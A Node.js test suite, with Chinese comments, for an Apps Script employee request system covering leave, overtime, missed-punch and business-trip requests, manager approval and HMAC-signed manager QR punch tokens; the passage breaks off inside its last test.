// 加班請假／忘打卡申請＋主管 QR（2026-10-09，Requests.gs）：驗證規則、撤銷、主管審核、預填資料、QR 簽章、打卡後告知結果。
const assert = require('assert');
const fs = require('fs');
const vm = require('vm');
const path = require('path');
const crypto = require('crypto');
const ROOT = path.join(__dirname, '..');
const codeSrc = fs.readFileSync(ROOT + '/apps-script/Code.gs', 'utf8');
function extract(src, name) {
  const i = src.indexOf('function ' + name + '('); if (i < 0) throw new Error('找不到 ' + name);
  let d = 0, j = src.indexOf('{', i);
  for (; j < src.length; j++) { if (src[j] === '{') d++; else if (src[j] === '}' && --d === 0) { j++; break; } }
  return src.slice(i, j);
}
function extractConst(src, name) {
  const i = src.indexOf('const ' + name + ' = ['); const j = src.indexOf('];', i);
  return src.slice(i, j + 2).replace('const ', 'var ');
}
let n = 0; const ok = (name, fn) => { fn(); n++; console.log('✓ ' + name); };

/* ── 假試算表 ── */
function sheet(name, rows) {
  const data = rows ? rows.map((r) => r.slice()) : [];
  return {
    name, data,
    getRange(r, c, nr, nc) {
      return {
        setValues(v) { v.forEach((row, i) => row.forEach((x, k) => { (data[r - 1 + i] = data[r - 1 + i] || [])[c - 1 + k] = x; })); },
        setValue(x) { (data[r - 1] = data[r - 1] || [])[c - 1] = x; },
        getValues() { return [data[r - 1].slice(c - 1, c - 1 + (nc || 1))]; },
        setNumberFormat() {},
      };
    },
    getRange_A1() {},
    appendRow(row) { data.push(row.slice()); },
    getLastColumn() { return data[0] ? data[0].length : 0; },
  };
}
function makeEnv(opts) {
  const sheets = {
    managers: sheet('managers', [['name', 'key', 'active'], ['測試主管', 'MK', 'true'], ['已停用', 'OLD', 'false']]),
  };
  const props = {};
  let nowIso = opts.now || '2026-10-09T16:00:00+08:00';
  const events = opts.events || [];
  // 申請編號＝'r'＋Date.now()＋Math.random 兩碼：同一毫秒送多筆時有 1/1296 會撞號（正式環境每筆隔好幾秒、又在鎖內，碰不到）。
  // 測試一毫秒內連送好幾筆，撞號就找錯列（2026-10-16 抓到 12 次失敗 2 次）→ 沙盒裡 random 改成依序遞增，編號一定不同。
  let rnd = 0;
  const seqMath = Object.assign(Object.create(Math), { random: () => (rnd++ % 1296) / 1296 });
  const sb = {
    console, Date, JSON, Math: seqMath, String, Number, isNaN, isFinite, parseInt, Object, Array, RegExp,
    CONFIG: { STORE_LAT: 24.78, STORE_LNG: 121.01 },
    getSS: () => ({ getSheetByName: (n) => sheets[n] || null, insertSheet: (n) => (sheets[n] = sheet(n)) }),
    readSheetAsObjects: (sh) => {
      const h = sh.data[0] || [];
      return { headers: h, rows: sh.data.slice(1).map((r, i) => { const o = { __rowIndex: i + 2 }; h.forEach((k, j) => { o[k] = r[j] === undefined ? '' : r[j]; }); return o; }) };
    },
    normCellDate: (v) => String(v), normCellTs: (v) => String(v),
    nowTaipeiIso: () => nowIso, todayTaipeiStr: () => nowIso.slice(0, 10),
    verifyLineIdToken_: (t) => (t ? String(t).replace('TOK_', '') : null),
    liffRosterByLine_: (uid) => uid === 'U1' ? { roster: { emp_id: 'E01', name: '測試一', key: 'k1' }, ss: sb.getSS() }
                         : uid === 'U2' ? { roster: { emp_id: 'E02', name: '測試二', key: 'k2' }, ss: sb.getSS() } : { error: 'not_bound' },
    liffThrottled_: () => false, liffSiteThrottled_: () => false,
    liffEvents_: () => events,
    liffPunchRead_: () => ({ headers: ['ts'], rows: events }),   // 2026-10-12 起 liffPunchFor_ 讀一次
    LockService: { getScriptLock: () => ({ tryLock: () => true, releaseLock() {} }) },
    PropertiesService: { getScriptProperties: () => ({ getProperty: (k) => props[k] || null, setProperty: (k, v) => { props[k] = v; } }) },
    Utilities: {
      getUuid: () => crypto.randomUUID(),
      computeHmacSha256Signature: (v, k) => Array.from(crypto.createHmac('sha256', k).update(v).digest()),
      base64EncodeWebSafe: (b) => Buffer.from(b).toString('base64').replace(/\+/g, '-').replace(/\//g, '_'),
      formatDate: () => '00:00',
    },
  };
  vm.createContext(sb);
  vm.runInContext([extractConst(codeSrc, 'LEAVE_TYPES'), extract(codeSrc, 'findManagerByKey'), extract(codeSrc, 'actingName_'), extract(codeSrc, 'sheetSafeText_'),
                   fs.readFileSync(ROOT + '/apps-script/Requests.gs', 'utf8')].join('\n'), sb);
  sb.__sheets = sheets; sb.__setNow = (v) => { nowIso = v; }; sb.__props = props;
  return sb;
}
const ev = (ts, type, status) => ({ ts, emp_id: 'E01', type, status: status || 'ok', distance_m: 3, accuracy_m: 10 });
const submit = (sb, b, tok) => sb.handleReqSubmit_(Object.assign({ id_token: tok || 'TOK_U1' }, b));

ok('請假：整天填時數、時段自動算時數；假別要在清單內、不能選出差', () => {
  const sb = makeEnv({});
  let r = submit(sb, { kind: 'leave', date: '2026-10-15', leave_type: '特休假', hours: 8, reason: '家裡有事' });
  assert(r.ok, JSON.stringify(r)); assert.strictEqual(r.request.hours, 8); assert.strictEqual(r.request.status, 'pending');
  r = submit(sb, { kind: 'leave', date: '2026-10-16', leave_type: '事假', start: '14:00', end: '18:00' });
  assert(r.ok); assert.strictEqual(r.request.hours, 4);
  assert.strictEqual(submit(sb, { kind: 'leave', date: '2026-10-17', leave_type: '出差', hours: 8 }).error, 'bad_leave_type');
  assert.strictEqual(submit(sb, { kind: 'leave', date: '2026-10-17', leave_type: '亂打', hours: 8 }).error, 'bad_leave_type');
  assert.strictEqual(submit(sb, { kind: 'leave', date: '2026-10-17', leave_type: '病假' }).error, 'bad_hours');
});
ok('同一天同一類有審核中的就擋（避免重複），取消後可以重送', () => {
  const sb = makeEnv({});
  const a = submit(sb, { kind: 'leave', date: '2026-10-15', leave_type: '特休假', hours: 8 });
  assert.strictEqual(submit(sb, { kind: 'leave', date: '2026-10-15', leave_type: '事假', hours: 4 }).error, 'duplicate');
  assert(sb.handleReqCancel_({ id_token: 'TOK_U1', id: a.request.id }).ok);
  assert(submit(sb, { kind: 'leave', date: '2026-10-15', leave_type: '事假', hours: 4 }).ok);
});
ok('加班：不分事前事後，原因必填、跨夜算對、超過 12 小時擋', () => {
  const sb = makeEnv({});
  assert.strictEqual(submit(sb, { kind: 'ot', date: '2026-10-11', start: '21:00', end: '22:30' }).error, 'need_reason');
  let r = submit(sb, { kind: 'ot', date: '2026-10-11', start: '21:00', end: '22:30', reason: '外送多' });
  assert.strictEqual(r.request.hours, 1.5);
  r = submit(sb, { kind: 'ot', date: '2026-10-05', start: '22:00', end: '01:00', reason: '盤點' });   // 事後、跨夜
  assert(r.ok); assert.strictEqual(r.request.hours, 3);
  assert.strictEqual(submit(sb, { kind: 'ot', date: '2026-10-12', start: '06:00', end: '20:00', reason: 'x' }).error, 'bad_time');
});
ok('忘打卡：只能 4 天內（2026-11-14 由 7 改 4）、不能未來；那天卡都有打成功就擋；只能補真的缺的那張', () => {
  const sb = makeEnv({ events: [ev('2026-10-08T17:02:00+08:00', 'in'), ev('2026-10-06T10:58:00+08:00', 'in'), ev('2026-10-06T19:03:00+08:00', 'out')] });
  assert.strictEqual(submit(sb, { kind: 'miss', date: '2026-10-01', miss_type: 'out', end: '22:00', reason: '忘記按' }).error, 'too_old');
  assert.strictEqual(submit(sb, { kind: 'miss', date: '2026-10-10', miss_type: 'out', end: '22:00', reason: '忘記按' }).error, 'bad_date');
  assert.strictEqual(submit(sb, { kind: 'miss', date: '2026-10-06', miss_type: 'out', end: '22:00', reason: '忘記按' }).error, 'not_missing');
  assert.strictEqual(submit(sb, { kind: 'miss', date: '2026-10-08', miss_type: 'in', start: '17:00', reason: '忘記按' }).error, 'not_missing');
  assert.strictEqual(submit(sb, { kind: 'miss', date: '2026-10-08', miss_type: 'out', end: '16:30', reason: '忘記按' }).error, 'bad_time');
  assert.strictEqual(submit(sb, { kind: 'miss', date: '2026-10-08', miss_type: 'out', end: '22:00' }).error, 'need_reason');
  const r = submit(sb, { kind: 'miss', date: '2026-10-08', miss_type: 'out', end: '22:00', reason: '忘記按' });
  assert(r.ok, JSON.stringify(r)); assert.strictEqual(r.summary, '10/8 忘打卡補登（下班 22:00）');
});
ok('忘打卡：被擋的卡不算有打（定位失準被擋的下班卡＝還是缺下班卡）；整天沒卡可補兩張', () => {
  const sb = makeEnv({ events: [ev('2026-10-07T16:55:00+08:00', 'in'), ev('2026-10-07T21:17:00+08:00', 'out', 'rejected_out_of_range')] });
  assert(submit(sb, { kind: 'miss', date: '2026-10-07', miss_type: 'out', end: '21:30', reason: '定位抓不到被擋' }).ok);
  const info = sb.handleReqInfo_({ id_token: 'TOK_U1', date: '2026-10-05' });
  assert.deepStrictEqual(JSON.parse(JSON.stringify(info.day.missing.options)), ['both']);
  assert(submit(sb, { kind: 'miss', date: '2026-10-05', miss_type: 'both', start: '09:00', end: '18:00', reason: '手機沒電' }).ok);
});
ok('忘打卡：第一段打齊、第二段整段沒打 → 可補另一段上班＋下班，不能和已打的段重疊（2026-11-10）', () => {
  const sb = makeEnv({ events: [ev('2026-10-06T09:56:00+08:00', 'in'), ev('2026-10-06T14:03:00+08:00', 'out')] });
  const d = sb.handleReqInfo_({ id_token: 'TOK_U1', date: '2026-10-06' }).day;
  assert.strictEqual(d.missing.options.join(), 'break,both');
  assert.strictEqual(submit(sb, { kind: 'miss', date: '2026-10-06', miss_type: 'both', start: '13:00', end: '20:30', reason: '忘記按' }).error, 'bad_time');
  assert.strictEqual(submit(sb, { kind: 'miss', date: '2026-10-06', miss_type: 'both', start: '08:00', end: '10:00', reason: '忘記按' }).error, 'bad_time');
  const r = submit(sb, { kind: 'miss', date: '2026-10-06', miss_type: 'both', start: '16:00', end: '20:30', reason: '忘記按' });
  assert(r.ok, JSON.stringify(r));
});
ok('撤銷：只能撤自己的、審核中的；別人撤不了', () => {
  const sb = makeEnv({});
  const a = submit(sb, { kind: 'leave', date: '2026-10-15', leave_type: '特休假', hours: 8 });
  assert.strictEqual(sb.handleReqCancel_({ id_token: 'TOK_U2', id: a.request.id }).error, 'not_found');
  assert(sb.handleMgrReqDecide_({ mgr_key: 'MK', id: a.request.id, decision: 'approve' }).ok);
  assert.strictEqual(sb.handleReqCancel_({ id_token: 'TOK_U1', id: a.request.id }).error, 'not_pending');
});
ok('主管：停用的主管金鑰擋；退回要寫理由；處理過的不能再處理；取消的不能核准', () => {
  const sb = makeEnv({});
  const a = submit(sb, { kind: 'leave', date: '2026-10-15', leave_type: '特休假', hours: 8 });
  const b = submit(sb, { kind: 'ot', date: '2026-10-11', start: '21:00', end: '22:30', reason: '外送多' });
  assert.strictEqual(sb.handleMgrReqPending_({ mgr_key: 'OLD' }).error, 'unauthorized');
  const pend = sb.handleMgrReqPending_({ mgr_key: 'MK' });
  assert.strictEqual(pend.items.length, 2); assert.strictEqual(pend.items[0].id, a.request.id);   // 最舊的在前
  assert.strictEqual(sb.handleMgrReqDecide_({ mgr_key: 'MK', id: b.request.id, decision: 'reject' }).error, 'need_reason');
  assert(sb.handleMgrReqDecide_({ mgr_key: 'MK', id: b.request.id, decision: 'reject', reason: '人力已足' }).ok);
  assert.strictEqual(sb.handleMgrReqDecide_({ mgr_key: 'MK', id: b.request.id, decision: 'approve' }).error, 'not_pending');
  const c = submit(sb, { kind: 'leave', date: '2026-10-20', leave_type: '事假', hours: 4 });
  sb.handleReqCancel_({ id_token: 'TOK_U1', id: c.request.id });
  assert(/取消/.test(sb.handleMgrReqDecide_({ mgr_key: 'MK', id: c.request.id, decision: 'approve' }).message));
});
ok('核定頁預填：mgr_req_day 只回那天「已核准」的，依工號分組', () => {
  const sb = makeEnv({});
  const a = submit(sb, { kind: 'leave', date: '2026-10-15', leave_type: '特休假', hours: 8 });
  submit(sb, { kind: 'ot', date: '2026-10-15', start: '21:00', end: '22:00', reason: 'x' });
  sb.handleMgrReqDecide_({ mgr_key: 'MK', id: a.request.id, decision: 'approve' });
  const d = sb.handleMgrReqDay_({ mgr_key: 'MK', date: '2026-10-15' });
  assert.strictEqual(d.by_emp.E01.length, 1); assert.strictEqual(d.by_emp.E01[0].leave_type, '特休假');
  assert.strictEqual(d.by_emp.E01[0].attach_id, '');   // 沒附證明＝空字串
});
ok('核定工時看證明（2026-10-30）：mgr_req_day 帶已核准申請的 attach_id', () => {
  const sb = makeEnv({});
  const a = submit(sb, { kind: 'leave', date: '2026-10-16', leave_type: '病假', hours: 8, attach_id: 'FILE_abc-123' });
  sb.handleMgrReqDecide_({ mgr_key: 'MK', id: a.request.id, decision: 'approve' });
  const d = sb.handleMgrReqDay_({ mgr_key: 'MK', date: '2026-10-16' });
  assert.strictEqual(d.by_emp.E01[0].attach_id, 'FILE_abc-123'); assert.strictEqual(d.by_emp.E01[0].has_attach, true);
});
ok('打卡後告知：核准／退回各告知一次，看過就不再出現', () => {
  const sb = makeEnv({});
  const a = submit(sb, { kind: 'leave', date: '2026-10-15', leave_type: '特休假', hours: 8 });
  const b = submit(sb, { kind: 'ot', date: '2026-10-11', start: '21:00', end: '22:30', reason: '外送多' });
  sb.handleMgrReqDecide_({ mgr_key: 'MK', id: a.request.id, decision: 'approve' });
  sb.handleMgrReqDecide_({ mgr_key: 'MK', id: b.request.id, decision: 'reject', reason: '人力已足' });
  const notes = sb.reqUnseenNotes_(sb.getSS(), 'E01');
  assert.strictEqual(notes.length, 2);
  assert(notes.some((x) => /^✓ 主管已核准：10\/15 特休假 整天 8 小時$/.test(x)), notes);
  assert(notes.some((x) => /^✕ 申請被退回：.*（人力已足）$/.test(x)), notes);
  assert.strictEqual(sb.reqUnseenNotes_(sb.getSS(), 'E01').length, 0);
});
ok('QR：同店、90 秒內、簽章對、主管在職才過；過期／別店／竄改／停用都擋', () => {
  const sb = makeEnv({});
  const t = sb.handleMgrQrToken_({ mgr_key: 'MK', store: 'mztjs' });
  assert(t.ok && /^mztjs~\d+~2~[A-Za-z0-9_-]{16}$/.test(t.token), t.token);
  const win = +t.token.split('~')[1], at = (w) => w * 30000 + 1000;
  assert(sb.reqQrVerify_(t.token, at(win)).ok);
  assert(sb.reqQrVerify_(t.token, at(win + 2)).ok);
  assert(!sb.reqQrVerify_(t.token, at(win + 3)).ok);
  assert(!sb.reqQrVerify_(t.token, at(win - 1)).ok);   // 未來的窗
  const parts = t.token.split('~'); parts[2] = '3';
  assert(!sb.reqQrVerify_(parts.join('~'), at(win)).ok);   // 改主管序＝簽章不符
  sb.__props.QR_STORE = 'cf';
  assert(/不是這家店/.test(sb.reqQrVerify_(t.token, at(win)).reason));
  sb.__props.QR_STORE = 'mztjs';
  sb.__sheets.managers.data[1][2] = 'false';
  assert(/停用/.test(sb.reqQrVerify_(t.token, at(win)).reason));
  assert.strictEqual(sb.handleMgrQrToken_({ mgr_key: 'MK' }).error, 'unauthorized');
});
ok('requests 分頁第一次送出才建立，表頭固定', () => {
  const sb = makeEnv({});
  assert(!sb.__sheets.requests);
  submit(sb, { kind: 'leave', date: '2026-10-15', leave_type: '特休假', hours: 8 });
  assert.strictEqual(sb.__sheets.requests.data[0].join(','), 'id,created_at,emp_id,name,kind,date,leave_type,start,end,hours,miss_type,reason,attach_id,status,decided_at,decided_by,reject_reason,seen_at,comp,voided_at,voided_by,void_reason,proxy_by,grp');   // grp：一次填兩段（2026-11-18）
});
/* ── 補休（2026-10-09 加；2026-11-01 改每月加減結算：加班不分換補休、補休不看餘額）── */
ok('補休：加班申請不再分加班費／換補休——comp 欄留空、摘要沒有「（換補休）」，送了 comp 也不存', () => {
  const sb = makeEnv({});
  let r = submit(sb, { kind: 'ot', date: '2026-10-11', start: '18:00', end: '21:00', reason: '盤點', comp: 'comp' });
  assert(r.ok, JSON.stringify(r)); assert.strictEqual(r.request.comp, undefined); assert(!/換補休/.test(r.summary), r.summary);
  const sh = sb.__sheets.requests, ci = sh.data[0].indexOf('comp');
  assert.strictEqual(ci, 18); assert.strictEqual(sh.data[1][ci], '');
  r = submit(sb, { kind: 'leave', date: '2026-10-15', leave_type: '事假', hours: 8, comp: 'comp' });
  assert.strictEqual(sh.data[2][ci], '');
});
ok('補休：舊的 18 欄 requests 分頁——讀得到、寫入時自動補表頭、欄位不錯位', () => {
  const sb = makeEnv({});
  const H18 = ['id', 'created_at', 'emp_id', 'name', 'kind', 'date', 'leave_type', 'start', 'end', 'hours', 'miss_type', 'reason', 'attach_id', 'status', 'decided_at', 'decided_by', 'reject_reason', 'seen_at'];
  const old = ['rold1', '2026-10-01T10:00:00+08:00', 'E01', '測試一', 'ot', '2026-10-01', '', '18:00', '20:00', 2, '', '舊的', '', 'approved', '2026-10-01T22:00:00+08:00', '測試主管', '', ''];
  sb.__sheets.requests = sheet('requests', [H18, old]);
  const info = sb.handleReqInfo_({ id_token: 'TOK_U1' });
  assert(info.ok); assert.strictEqual(info.requests[0].kind, 'ot');
  const r = submit(sb, { kind: 'ot', date: '2026-10-11', start: '18:00', end: '21:00', reason: '盤點' });
  assert(r.ok, JSON.stringify(r));
  const d = sb.__sheets.requests.data;
  assert.strictEqual(d[0].length, 24); assert.strictEqual(d[0][22], 'proxy_by'); assert.strictEqual(d[0][23], 'grp'); assert.strictEqual(d[2][23], '');   // 2026-11-18 多 grp（一張的單空白）； assert.strictEqual(d[0][18], 'comp'); assert.strictEqual(d[0][21], 'void_reason');   // 2026-10-26 起多 voided_* 三欄
  assert.strictEqual(d[2][18], ''); assert.strictEqual(d[2][4], 'ot'); assert.strictEqual(d[2][13], 'pending');
  assert.strictEqual(d[1].length, 18);   // 舊列原封不動
  assert(sb.handleMgrReqDecide_({ mgr_key: 'MK', id: r.request.id, decision: 'approve' }).ok);
  assert.strictEqual(sb.__sheets.requests.data[2][13], 'approved');
  const day = sb.handleMgrReqDay_({ mgr_key: 'MK', date: '2026-10-11' });
  assert(!/換補休/.test(day.by_emp.E01[0].summary));
});
ok('補休：請假假別「補休」放行（不在 LEAVE_TYPES 白名單）；店家後端沒有薪資時不擋', () => {
  const sb = makeEnv({});
  const r = submit(sb, { kind: 'leave', date: '2026-10-20', leave_type: '補休', hours: 4 });
  assert(r.ok, JSON.stringify(r)); assert.strictEqual(r.request.leave_type, '補休');
});
ok('補休：和薪資同專案（光復）時——正職不看餘額照收（先休後補），計時同仁擋', () => {
  const sb = makeEnv({});
  let ft = true;
  sb.payRead = () => [{ emp_id: 'E01', store: 'SSLGF', is_full_time: ft }];
  sb.payIsFt = (m) => m.is_full_time === true;
  let r = submit(sb, { kind: 'leave', date: '2026-10-20', leave_type: '補休', hours: 8 });   // 沒有任何加班也收
  assert(r.ok, JSON.stringify(r));
  ft = false;
  r = submit(sb, { kind: 'leave', date: '2026-10-21', leave_type: '補休', hours: 1 });
  assert.strictEqual(r.error, 'comp_not_allowed');
  sb.payRead = () => [];   // 主檔查不到＝不擋，交給主管
  r = submit(sb, { kind: 'leave', date: '2026-10-22', leave_type: '補休', hours: 1 });
  assert(r.ok, JSON.stringify(r));
});
ok('liff_punch 帶 QR：驗過才用店家座標打卡（距離 0）、記 qr_punch；QR 錯就不打卡；打卡成功回申請結果告知', () => {
  const sb = makeEnv({});
  const keep = ['verifyLineIdToken_', 'liffRosterByLine_', 'liffThrottled_', 'liffSiteThrottled_', 'liffEvents_', 'liffPunchRead_'].map((k) => [k, sb[k]]);
  vm.runInContext(fs.readFileSync(ROOT + '/apps-script/Liff.gs', 'utf8') + '\n' + extract(codeSrc, 'lastCountedEvent'), sb);
  keep.forEach(([k, v]) => { sb[k] = v; });   // Liff.gs 會蓋掉這幾支假的，蓋回來
  // Liff.gs 會重新定義 liffThrottled_ 等；這裡只測 liffPunchFor_，打卡本身用假的 handleClock 接住參數
  const calls = []; sb.handleClock = (b) => { calls.push(b); return { ok: true, status: 'ok', ts: '2026-10-09T16:00:05+08:00' }; };
  sb.CacheService = { getScriptCache: () => ({ get: () => null, put() {}, remove() {} }) };
  const t = sb.handleMgrQrToken_({ mgr_key: 'MK', store: 'gk' });
  const me = { emp_id: 'E01', name: '測試一', key: 'k1', device_id: 'D1' };
  const a = submit(sb, { kind: 'leave', date: '2026-10-15', leave_type: '特休假', hours: 8 });
  sb.handleMgrReqDecide_({ mgr_key: 'MK', id: a.request.id, decision: 'approve' });
  let r = sb.liffPunchFor_('U1', me, sb.getSS(), 'in', { qr: t.token, lat: 0, lng: 0, accuracy: 3000 });
  assert(r.ok && r.via_qr, JSON.stringify(r));
  assert.strictEqual(calls[0].lat, 24.78); assert.strictEqual(calls[0].lng, 121.01); assert.strictEqual(calls[0].accuracy, 0);
  assert.strictEqual(sb.__sheets.qr_punch.data[1].join('|'), '2026-10-09T16:00:05+08:00|E01|in|測試主管');
  assert.strictEqual(r.req_notes.length, 1);
  r = sb.liffPunchFor_('U1', me, sb.getSS(), 'out', { qr: t.token.slice(0, -1) + (t.token.slice(-1) === 'A' ? 'B' : 'A') });
  assert(!r.ok && r.status === 'qr_invalid'); assert.strictEqual(calls.length, 1);
  r = sb.liffPunchFor_('U1', me, sb.getSS(), 'out', { lat: 24.7, lng: 121, accuracy: 10 });   // 沒帶 QR＝照舊用手機定位
  assert.strictEqual(calls[1].lat, 24.7); assert(!r.via_qr);
});
ok('審查 #2 跨夜班：D 晚上上班、D+1 凌晨下班＝D 不缺卡；D+1 只缺下班卡，不會多報上班卡', () => {
  const sb = makeEnv({ events: [ev('2026-10-06T18:00:00+08:00', 'in'), ev('2026-10-07T01:00:00+08:00', 'out'), ev('2026-10-07T18:00:00+08:00', 'in')] });
  const d6 = sb.handleReqInfo_({ id_token: 'TOK_U1', date: '2026-10-06' }).day;
  assert.strictEqual(d6.missing.options.join(), 'break,both', JSON.stringify(d6.missing));   // 卡都齊了：可補中間休息（2026-11-02）或另一段班整段（2026-11-10）
  assert(d6.punches.some((p) => p.hm === '01:00(+1)'), JSON.stringify(d6.punches));
  const d7 = sb.handleReqInfo_({ id_token: 'TOK_U1', date: '2026-10-07' }).day;
  assert.strictEqual(d7.missing.options.join(), 'out,break', JSON.stringify(d7.missing));
  assert(submit(sb, { kind: 'miss', date: '2026-10-07', miss_type: 'out', end: '01:30', reason: '忘記按' }).ok);   // 補隔天凌晨下班
  assert.strictEqual(submit(sb, { kind: 'miss', date: '2026-10-07', miss_type: 'out', end: '02:00', reason: '忘記按' }).error, 'duplicate');
});
ok('審查 #2 跨夜班：忘了上班卡、只有隔天凌晨下班卡 → 歸前一天，缺的是上班卡（不是整天兩張）', () => {
  const sb = makeEnv({ events: [ev('2026-10-07T01:00:00+08:00', 'out')] });
  const d6 = sb.handleReqInfo_({ id_token: 'TOK_U1', date: '2026-10-06' }).day;
  assert.strictEqual(d6.missing.options.join(), 'in'); assert(d6.missing.lone_out_next);
  assert(submit(sb, { kind: 'miss', date: '2026-10-06', miss_type: 'in', start: '18:00', reason: '忘記按' }).ok);
});
ok('審查 #3 今天：跨夜的下班時間（＝明天）或還沒到的時間都不能補', () => {
  const sb = makeEnv({ now: '2026-10-09T16:00:00+08:00' });
  assert.strictEqual(submit(sb, { kind: 'miss', date: '2026-10-09', miss_type: 'both', start: '10:00', end: '02:00', reason: '忘記按' }).error, 'bad_time');
  assert.strictEqual(submit(sb, { kind: 'miss', date: '2026-10-09', miss_type: 'both', start: '10:00', end: '17:00', reason: '忘記按' }).error, 'bad_time');
  assert(submit(sb, { kind: 'miss', date: '2026-10-09', miss_type: 'both', start: '10:00', end: '15:00', reason: '忘記按' }).ok);
});

ok('中間休息沒打卡（2026-11-02）：整段班可補「下班＋回來上班」一組；要在那段班之內、回來晚於下班；摘要寫清楚', () => {
  const sb = makeEnv({ events: [ev('2026-10-08T08:49:00+08:00', 'in'), ev('2026-10-08T21:55:00+08:00', 'out')] });
  const d = sb.handleReqInfo_({ id_token: 'TOK_U1', date: '2026-10-08' }).day;
  assert.strictEqual(d.missing.options.join(), 'break,both');
  assert.deepStrictEqual(JSON.parse(JSON.stringify(d.missing.spans)), [{ in: '08:49', out: '21:55', out_next: false }]);
  const B = (end, start, o) => submit(sb, Object.assign({ kind: 'miss', date: '2026-10-08', miss_type: 'break', end, start, reason: '忘記按' }, o || {}));
  assert.strictEqual(B('', '18:00').error, 'bad_time');
  assert.strictEqual(B('12:00', '').error, 'bad_time');
  assert.strictEqual(B('18:00', '12:00').message, '回來上班時間要比休息開始晚');
  assert.strictEqual(B('08:00', '12:00').message, '休息時間要在 08:49 上班到 21:55 下班之間');
  assert.strictEqual(B('12:00', '22:30').message, '休息時間要在 08:49 上班到 21:55 下班之間');
  assert.strictEqual(B('12:00', '18:00', { reason: '' }).error, 'need_reason');
  const r = B('12:00', '18:00');
  assert(r.ok, JSON.stringify(r)); assert.strictEqual(r.summary, '10/8 忘打卡補登（中間休息：下班 12:00、回來上班 18:00）');
  assert.strictEqual(r.request.miss_type, 'break'); assert.strictEqual(r.request.end, '12:00'); assert.strictEqual(r.request.start, '18:00');
  assert.strictEqual(B('13:00', '17:00').error, 'duplicate');
});
ok('中間休息：還在上班中（只有上班卡）也能補；今天不能補還沒到的回來時間；跨夜班用上班卡起算', () => {
  const sb = makeEnv({ now: '2026-10-09T18:30:00+08:00', events: [ev('2026-10-09T08:49:00+08:00', 'in'), ev('2026-10-06T18:00:00+08:00', 'in'), ev('2026-10-07T03:00:00+08:00', 'out')] });
  const d = sb.handleReqInfo_({ id_token: 'TOK_U1', date: '2026-10-09' }).day;
  assert.strictEqual(d.missing.options.join(), 'out,break');
  assert.strictEqual(submit(sb, { kind: 'miss', date: '2026-10-09', miss_type: 'break', end: '12:00', start: '19:00', reason: '忘記按' }).message, '不能補登還沒到的時間');
  assert(submit(sb, { kind: 'miss', date: '2026-10-09', miss_type: 'break', end: '12:00', start: '18:00', reason: '忘記按' }).ok);
  // 10/6 18:00–10/7 03:00：休息 23:00、回來 00:30（跨午夜）要收；回來 04:00 超出下班卡要擋
  assert.strictEqual(submit(sb, { kind: 'miss', date: '2026-10-06', miss_type: 'break', end: '23:00', start: '04:00', reason: '忘記按' }).error, 'bad_time');
  assert(submit(sb, { kind: 'miss', date: '2026-10-06', miss_type: 'break', end: '23:00', start: '00:30', reason: '忘記按' }).ok);
});

/* ── 2026-10-09 第二批：出差單、批次核准、下班超時提示加班 ── */
ok('出差：整天填時數／只一段算時數；地點、事由必填，地點最多 40 字；存成 leave_type＝出差、reason＝地點＋事由', () => {
  const sb = makeEnv({});
  let r = submit(sb, { kind: 'trip', date: '2026-10-12', hours: 8, place: '台中央廚', why: '支援盤點' });
  assert(r.ok, JSON.stringify(r));
  assert.strictEqual(r.summary, '10/12 出差 整天 8 小時（地點：台中央廚）');
  assert.strictEqual(r.request.leave_type, '出差'); assert.strictEqual(r.request.reason, '地點：台中央廚；事由：支援盤點');
  r = submit(sb, { kind: 'trip', date: '2026-10-13', start: '13:00', end: '17:30', place: '總部', why: '開會' });
  assert(r.ok); assert.strictEqual(r.request.hours, 4.5); assert.strictEqual(r.summary, '10/13 出差 13:00–17:30 4.5 小時（地點：總部）');
  assert.strictEqual(submit(sb, { kind: 'trip', date: '2026-10-14', hours: 8, why: 'x' }).error, 'need_place');
  assert.strictEqual(submit(sb, { kind: 'trip', date: '2026-10-14', hours: 8, place: '總部' }).error, 'need_reason');
  assert.strictEqual(submit(sb, { kind: 'trip', date: '2026-10-14', hours: 8, place: '字'.repeat(41), why: 'x' }).error, 'bad_place');
  assert.strictEqual(submit(sb, { kind: 'trip', date: '2026-10-14', place: '總部', why: 'x' }).error, 'bad_hours');
  assert.strictEqual(submit(sb, { kind: 'trip', date: '2027-02-01', hours: 8, place: '總部', why: 'x' }).error, 'bad_date');   // 超過 90 天
  assert.strictEqual(submit(sb, { kind: 'trip', date: '2026-10-32', hours: 8, place: '總部', why: 'x' }).error, 'bad_date');   // Codex#13 不存在的日子
  assert.strictEqual(submit(sb, { kind: 'trip', date: '2026-11-31', hours: 8, place: '總部', why: 'x' }).error, 'bad_date');
  assert.strictEqual(submit(sb, { kind: 'trip', date: '2027-02-29', hours: 8, place: '總部', why: 'x' }).error, 'bad_date');
  assert.strictEqual(submit(sb, { kind: 'trip', date: '2026-09-30', hours: 8, place: '總部', why: 'x' }).error, 'too_old');   // 上個月、超過 4 天前（2026-12-15：出差自己申請改當月份都能補，所以改用上月 9/30 測）
  assert(submit(sb, { kind: 'trip', date: '2026-10-05', hours: 8, place: '總部', why: 'x' }).ok);   // 4 天內可補
  // 2026-11-14：請假／加班／出差都改 4 天前（今天 10/09 → 10/05 可、10/04 擋，要店長代開）
  // 2026-12-15：請假、出差自己申請改成「當月份（或 4 天內）」→ 10/04 也可（同月）、上月 9/30 才擋；加班照舊 4 天
  assert(submit(sb, { kind: 'leave', date: '2026-10-05', leave_type: '事假', hours: 4 }).ok);
  assert(submit(sb, { kind: 'leave', date: '2026-10-04', leave_type: '事假', hours: 4 }).ok);
  const old = submit(sb, { kind: 'leave', date: '2026-09-30', leave_type: '事假', hours: 4 });
  assert.strictEqual(old.error, 'too_old'); assert.strictEqual(old.message, '只能自己補申請當月份（或 4 天內）的請假，更早的請店長代開');
  assert(submit(sb, { kind: 'ot', date: '2026-10-05', start: '21:00', end: '22:00', reason: 'x' }).ok);
  const oldOt = submit(sb, { kind: 'ot', date: '2026-10-04', start: '21:00', end: '22:00', reason: 'x' });
  assert.strictEqual(oldOt.error, 'too_old'); assert.strictEqual(oldOt.message, '超過 4 天不能自己申請加班，請店長代開');
  assert.strictEqual(submit(sb, { kind: 'trip', date: '2026-10-12', hours: 4, place: '總部', why: 'x' }).error, 'duplicate');
  // 地點裡的全形分號換掉，reason 才拆得回來
  r = submit(sb, { kind: 'trip', date: '2026-10-20', hours: 8, place: '台中；美村', why: 'x' });
  assert.strictEqual(sb.reqTripPlace_(r.request.reason), '台中，美村');
  // 核准後核定頁拿得到（mgr_req_day），請假欄位＝出差
  sb.handleMgrReqDecide_({ mgr_key: 'MK', id: r.request.id, decision: 'approve' });
